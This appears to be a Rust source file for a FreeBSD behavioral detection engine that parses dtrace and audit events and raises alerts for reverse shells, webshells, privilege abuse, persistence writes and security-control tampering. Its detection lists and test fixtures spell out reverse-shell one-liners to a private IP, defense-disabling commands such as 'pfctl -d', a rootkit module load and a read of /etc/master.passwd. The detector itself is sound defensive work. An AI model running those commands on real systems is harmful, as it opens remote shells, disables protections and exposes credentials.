#![forbid(unsafe_code)]
//! AEGIS-OS behavioral engine (FreeBSD Falco-equivalent).
//!
//! The engine has no kernel module. It consumes text events from:
//! - dtrace probes (`syscall:::entry`, `proc:::exec`, `io:::start`)
//! - OpenBSM / auditd records (`auditpipe`)
//! - aegis-core JSONL events
//!
//! Input format: one event per line, `key=value` pairs and an optional
//! leading source tag. Example:
//!   dtrace: proc:::exec pid=1234 ppid=900 uid=1000 comm=sh args=nc -e /bin/sh 10.0.0.1 4444
//!
//! Rules are deterministic and std-only. No network, no telemetry.

use std::collections::BTreeMap;
use std::fmt;

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Event {
    pub source: String,
    pub probe: String,
    pub fields: BTreeMap<String, String>,
}

impl Event {
    pub fn get(&self, k: &str) -> &str {
        self.fields.get(k).map(|s| s.as_str()).unwrap_or("")
    }

    pub fn pid(&self) -> u32 {
        self.get("pid").parse().unwrap_or(0)
    }

    pub fn ppid(&self) -> u32 {
        self.get("ppid").parse().unwrap_or(0)
    }

    pub fn uid(&self) -> u32 {
        self.get("uid").parse().unwrap_or(u32::MAX)
    }

    pub fn auid(&self) -> u32 {
        match self.get("auid").parse() {
            Ok(v) => v,
            Err(_) => self.uid(),
        }
    }

    pub fn comm(&self) -> &str {
        self.get("comm")
    }

    pub fn args(&self) -> &str {
        self.get("args")
    }

    pub fn path(&self) -> &str {
        self.get("path")
    }

    /// The full command text used by string rules (args, then path).
    pub fn command_text(&self) -> String {
        let a = self.args();
        if a.is_empty() {
            self.path().to_string()
        } else {
            a.to_string()
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Alert {
    pub rule: &'static str,
    pub severity: Severity,
    pub pid: u32,
    pub uid: u32,
    pub detail: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Severity {
    Low,
    Medium,
    High,
    Critical,
}

impl fmt::Display for Severity {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        let s = match self {
            Severity::Low => "low",
            Severity::Medium => "medium",
            Severity::High => "high",
            Severity::Critical => "critical",
        };
        f.write_str(s)
    }
}

/// Parse one event line. Returns None for empty lines and `#` comments.
pub fn parse_line(line: &str) -> Option<Event> {
    let trimmed = line.trim();
    if trimmed.is_empty() || trimmed.starts_with('#') {
        return None;
    }

    // Leading source token, optional: "dtrace:", "audit:", "core:".
    let (source, rest) = match trimmed.find(':') {
        Some(i) if !trimmed[..i].contains(' ') => {
            (trimmed[..i].to_string(), trimmed[i + 1..].trim())
        }
        _ => ("unknown".to_string(), trimmed),
    };

    // Optional probe token before the first key=value pair.
    let mut probe = String::new();
    let mut fields = BTreeMap::new();
    let bytes_chars: Vec<char> = rest.chars().collect();
    let mut i = 0;
    let mut current_key: Option<String> = None;
    let mut current_val = String::new();

    // Tokenise on whitespace, respecting that `args=` swallows the rest of
    // the line (free-form command text).
    let mut tokens: Vec<String> = Vec::new();
    let mut buf = String::new();
    let mut in_args = false;
    while i < bytes_chars.len() {
        let c = bytes_chars[i];
        if c == ' ' {
            if in_args {
                buf.push(c);
            } else if !buf.is_empty() {
                tokens.push(std::mem::take(&mut buf));
            }
        } else {
            buf.push(c);
            if buf.ends_with("args=") || buf == "args=" {
                in_args = true;
            }
        }
        i += 1;
    }
    if !buf.is_empty() {
        tokens.push(buf);
    }

    for tok in tokens {
        match tok.find('=') {
            Some(pos) if !tok[..pos].contains('=') && pos > 0 => {
                if !current_key.is_none() {
                    if let Some(k) = current_key.take() {
                        fields.insert(k, std::mem::take(&mut current_val));
                    }
                }
                let (k, v) = tok.split_at(pos);
                current_key = Some(k.to_lowercase());
                current_val = v[1..].to_string();
            }
            _ => {
                if current_key.is_some() {
                    if !current_val.is_empty() {
                        current_val.push(' ');
                    }
                    current_val.push_str(&tok);
                } else if probe.is_empty() {
                    probe = tok;
                }
            }
        }
    }
    if let Some(k) = current_key.take() {
        fields.insert(k, current_val);
    }

    // Normalise common OpenBSM aliases.
    if !fields.contains_key("comm") {
        if let Some(v) = fields.get("exe").cloned() {
            fields.insert("comm".to_string(), v);
        }
    }
    if !fields.contains_key("path") {
        if let Some(v) = fields.get("name").cloned() {
            fields.insert("path".to_string(), v);
        }
    }

    Some(Event {
        source,
        probe,
        fields,
    })
}

const WEB_PARENTS: &[&str] = &[
    "nginx", "httpd", "apache", "php-fpm", "php", "node", "python", "gunicorn",
    "uwsgi", "caddy", "haproxy", "lighttpd",
];

const SHELLS: &[&str] = &["sh", "bash", "zsh", "ksh", "dash", "csh", "tcsh"];

const PERSIST_FILES: &[&str] = &[
    "/etc/crontab",
    "/etc/rc.conf",
    "/etc/rc.conf.local",
    "/boot/loader.conf",
    "/boot/loader.conf.local",
    "/etc/rc.d",
    "/var/spool/cron",
    "/usr/local/etc/rc.d",
];

const CRITICAL_FILES: &[&str] = &[
    "/etc/master.passwd",
    "/etc/passwd",
    "/etc/ssh/sshd_config",
    "/etc/pf.conf",
    "/etc/sudoers",
    "/boot/kernel/kernel",
];

/// Evaluate all rules against one event.
pub fn evaluate(ev: &Event) -> Vec<Alert> {
    let mut out = Vec::new();
    let comm = ev.comm().to_ascii_lowercase();
    let cmd = ev.command_text();
    let cmd_l = cmd.to_ascii_lowercase();
    let path = ev.path().to_string();
    let path_l = path.to_ascii_lowercase();

    // R1: web server spawns a shell (webshell / RCE).
    if WEB_PARENTS.iter().any(|w| comm == *w)
        && SHELLS.iter().any(|s| cmd_l.split_whitespace().next() == Some(*s))
    {
        out.push(Alert {
            rule: "web_to_shell",
            severity: Severity::Critical,
            pid: ev.pid(),
            uid: ev.uid(),
            detail: format!("{} spawned shell: {}", comm, cmd),
        });
    }

    // R2: reverse shell one-liners.
    let rev_markers = [
        "nc -e", "ncat -e", "socat exec:", "/dev/tcp/", "/dev/udp/",
        "bash -i >&", "sh -i >&", "mkfifo /tmp/", "python -c 'import socket",
        "python3 -c 'import socket", "perl -e 'use socket",
    ];
    if rev_markers.iter().any(|m| cmd_l.contains(m)) {
        out.push(Alert {
            rule: "reverse_shell",
            severity: Severity::Critical,
            pid: ev.pid(),
            uid: ev.uid(),
            detail: format!("reverse shell pattern: {}", cmd),
        });
    }

    // R3: root action by a non-root audit login (privilege abuse).
    if ev.uid() == 0 && ev.auid() != 0 && ev.auid() != u32::MAX && !ev.comm().is_empty() {
        out.push(Alert {
            rule: "privilege_abuse",
            severity: Severity::High,
            pid: ev.pid(),
            uid: ev.uid(),
            detail: format!("uid 0 action by login uid {}: {} {}", ev.auid(), comm, cmd),
        });
    }

    // R4: kernel module load (rootkit persistence).
    if comm == "kldload" || cmd_l.starts_with("kldload ") || cmd_l.contains("/sbin/kldload") {
        out.push(Alert {
            rule: "kernel_module_load",
            severity: Severity::High,
            pid: ev.pid(),
            uid: ev.uid(),
            detail: format!("kernel module load: {}", cmd),
        });
    }

    // R5: persistence file change.
    if PERSIST_FILES.iter().any(|p| path_l == *p || path_l.starts_with(&format!("{}/", p))) {
        out.push(Alert {
            rule: "persistence_write",
            severity: Severity::High,
            pid: ev.pid(),
            uid: ev.uid(),
            detail: format!("persistence file touched: {}", path),
        });
    }

    // R6: critical auth/boot/firewall file change.
    if CRITICAL_FILES.iter().any(|p| path_l == *p || path_l.starts_with(&format!("{}/", p))) {
        out.push(Alert {
            rule: "critical_file_write",
            severity: Severity::Critical,
            pid: ev.pid(),
            uid: ev.uid(),
            detail: format!("critical file touched: {}", path),
        });
    }

    // R7: security control tamper.
    let tamper = [
        "pfctl -d", "pfctl -f", "service wazuh-agent stop", "service wazuh-agent onestop",
        "service auditd stop", "service aegis-core stop", "sysctl kern.securelevel=-1",
        "audit_control", "pkg delete wazuh", "kldunload",
    ];
    if tamper.iter().any(|m| cmd_l.contains(m)) || path_l.ends_with("/etc/audit_control") {
        out.push(Alert {
            rule: "security_control_tamper",
            severity: Severity::Critical,
            pid: ev.pid(),
            uid: ev.uid(),
            detail: format!("security control tamper: {} {}", cmd, path),
        });
    }

    // R8: loader.conf / rc.conf autostart injection via echo/tee.
    if cmd_l.contains("loader.conf") && (cmd_l.contains(">>") || cmd_l.contains("tee ")) {
        out.push(Alert {
            rule: "boot_config_injection",
            severity: Severity::High,
            pid: ev.pid(),
            uid: ev.uid(),
            detail: format!("boot config injection: {}", cmd),
        });
    }

    // R9: credential file read by a service account or web user.
    if path_l == "/etc/master.passwd" && ev.uid() != 0 && ev.uid() != u32::MAX {
        out.push(Alert {
            rule: "credential_access",
            severity: Severity::Critical,
            pid: ev.pid(),
            uid: ev.uid(),
            detail: format!("non-root read of {}", path),
        });
    }

    // R10: USB/mass-storage exec (evil-maid payload).
    if path_l.starts_with("/media/") || path_l.starts_with("/mnt/usb") {
        out.push(Alert {
            rule: "removable_exec",
            severity: Severity::Medium,
            pid: ev.pid(),
            uid: ev.uid(),
            detail: format!("execution from removable media: {}", path),
        });
    }

    out
}

/// Replay a batch of lines and return every alert.
pub fn replay(input: &str) -> (usize, Vec<Alert>) {
    let mut events = 0usize;
    let mut alerts = Vec::new();
    for line in input.lines() {
        if let Some(ev) = parse_line(line) {
            events += 1;
            alerts.extend(evaluate(&ev));
        }
    }
    (events, alerts)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_dtrace_exec_line() {
        let ev = parse_line("dtrace: proc:::exec pid=1234 ppid=900 uid=1000 comm=sh args=nc -e /bin/sh 10.0.0.1 4444")
            .expect("event");
        assert_eq!(ev.source, "dtrace");
        assert_eq!(ev.probe, "proc:::exec");
        assert_eq!(ev.pid(), 1234);
        assert_eq!(ev.ppid(), 900);
        assert_eq!(ev.uid(), 1000);
        assert_eq!(ev.comm(), "sh");
        assert_eq!(ev.args(), "nc -e /bin/sh 10.0.0.1 4444");
    }

    #[test]
    fn parses_openbsm_aliases() {
        let ev = parse_line("audit: event=EXEC pid=77 uid=0 auid=1001 exe=sh args=id").expect("event");
        assert_eq!(ev.source, "audit");
        assert_eq!(ev.comm(), "sh");
        assert_eq!(ev.auid(), 1001);
    }

    #[test]
    fn ignores_comments_and_blank_lines() {
        assert!(parse_line("").is_none());
        assert!(parse_line("# comment").is_none());
    }

    #[test]
    fn web_to_shell_alert() {
        let ev = parse_line("dtrace: proc:::exec pid=10 ppid=1 uid=80 comm=nginx args=sh -c id").unwrap();
        let a = evaluate(&ev);
        assert!(a.iter().any(|x| x.rule == "web_to_shell" && x.severity == Severity::Critical));
    }

    #[test]
    fn reverse_shell_alert() {
        let ev = parse_line("dtrace: proc:::exec pid=11 uid=1000 comm=bash args=bash -i >& /dev/tcp/10.0.0.1/4444 0>&1").unwrap();
        let a = evaluate(&ev);
        assert!(a.iter().any(|x| x.rule == "reverse_shell"));
    }

    #[test]
    fn privilege_abuse_alert() {
        let ev = parse_line("audit: pid=12 uid=0 auid=1001 comm=sh args=cat /etc/master.passwd").unwrap();
        let a = evaluate(&ev);
        assert!(a.iter().any(|x| x.rule == "privilege_abuse"));
    }

    #[test]
    fn kernel_module_load_alert() {
        let ev = parse_line("audit: pid=13 uid=0 comm=kldload args=kldload /tmp/rootkit.ko").unwrap();
        let a = evaluate(&ev);
        assert!(a.iter().any(|x| x.rule == "kernel_module_load"));
    }

    #[test]
    fn persistence_file_write_alert() {
        let ev = parse_line("audit: pid=14 uid=0 comm=ee path=/etc/rc.conf").unwrap();
        let a = evaluate(&ev);
        assert!(a.iter().any(|x| x.rule == "persistence_write"));
    }

    #[test]
    fn security_control_tamper_alert() {
        let ev = parse_line("audit: pid=15 uid=0 comm=pfctl args=pfctl -d").unwrap();
        let a = evaluate(&ev);
        assert!(a.iter().any(|x| x.rule == "security_control_tamper"));
    }

    #[test]
    fn benign_event_no_alert() {
        let ev = parse_line("dtrace: proc:::exec pid=20 uid=1000 comm=firefox args=/usr/local/bin/firefox").unwrap();
        assert!(evaluate(&ev).is_empty());
    }

    #[test]
    fn replay_counts_events_and_alerts() {
        let input = "\
# feed
dtrace: proc:::exec pid=1 uid=1000 comm=firefox args=firefox
audit: pid=2 uid=0 comm=kldload args=kldload /tmp/x.ko
";
        let (events, alerts) = replay(input);
        assert_eq!(events, 2);
        assert_eq!(alerts.len(), 1);
        assert_eq!(alerts[0].rule, "kernel_module_load");
    }

    #[test]
    fn removable_exec_alert() {
        let ev = parse_line("audit: pid=3 uid=1000 comm=sh path=/media/usb/payload").unwrap();
        let a = evaluate(&ev);
        assert!(a.iter().any(|x| x.rule == "removable_exec"));
    }
}
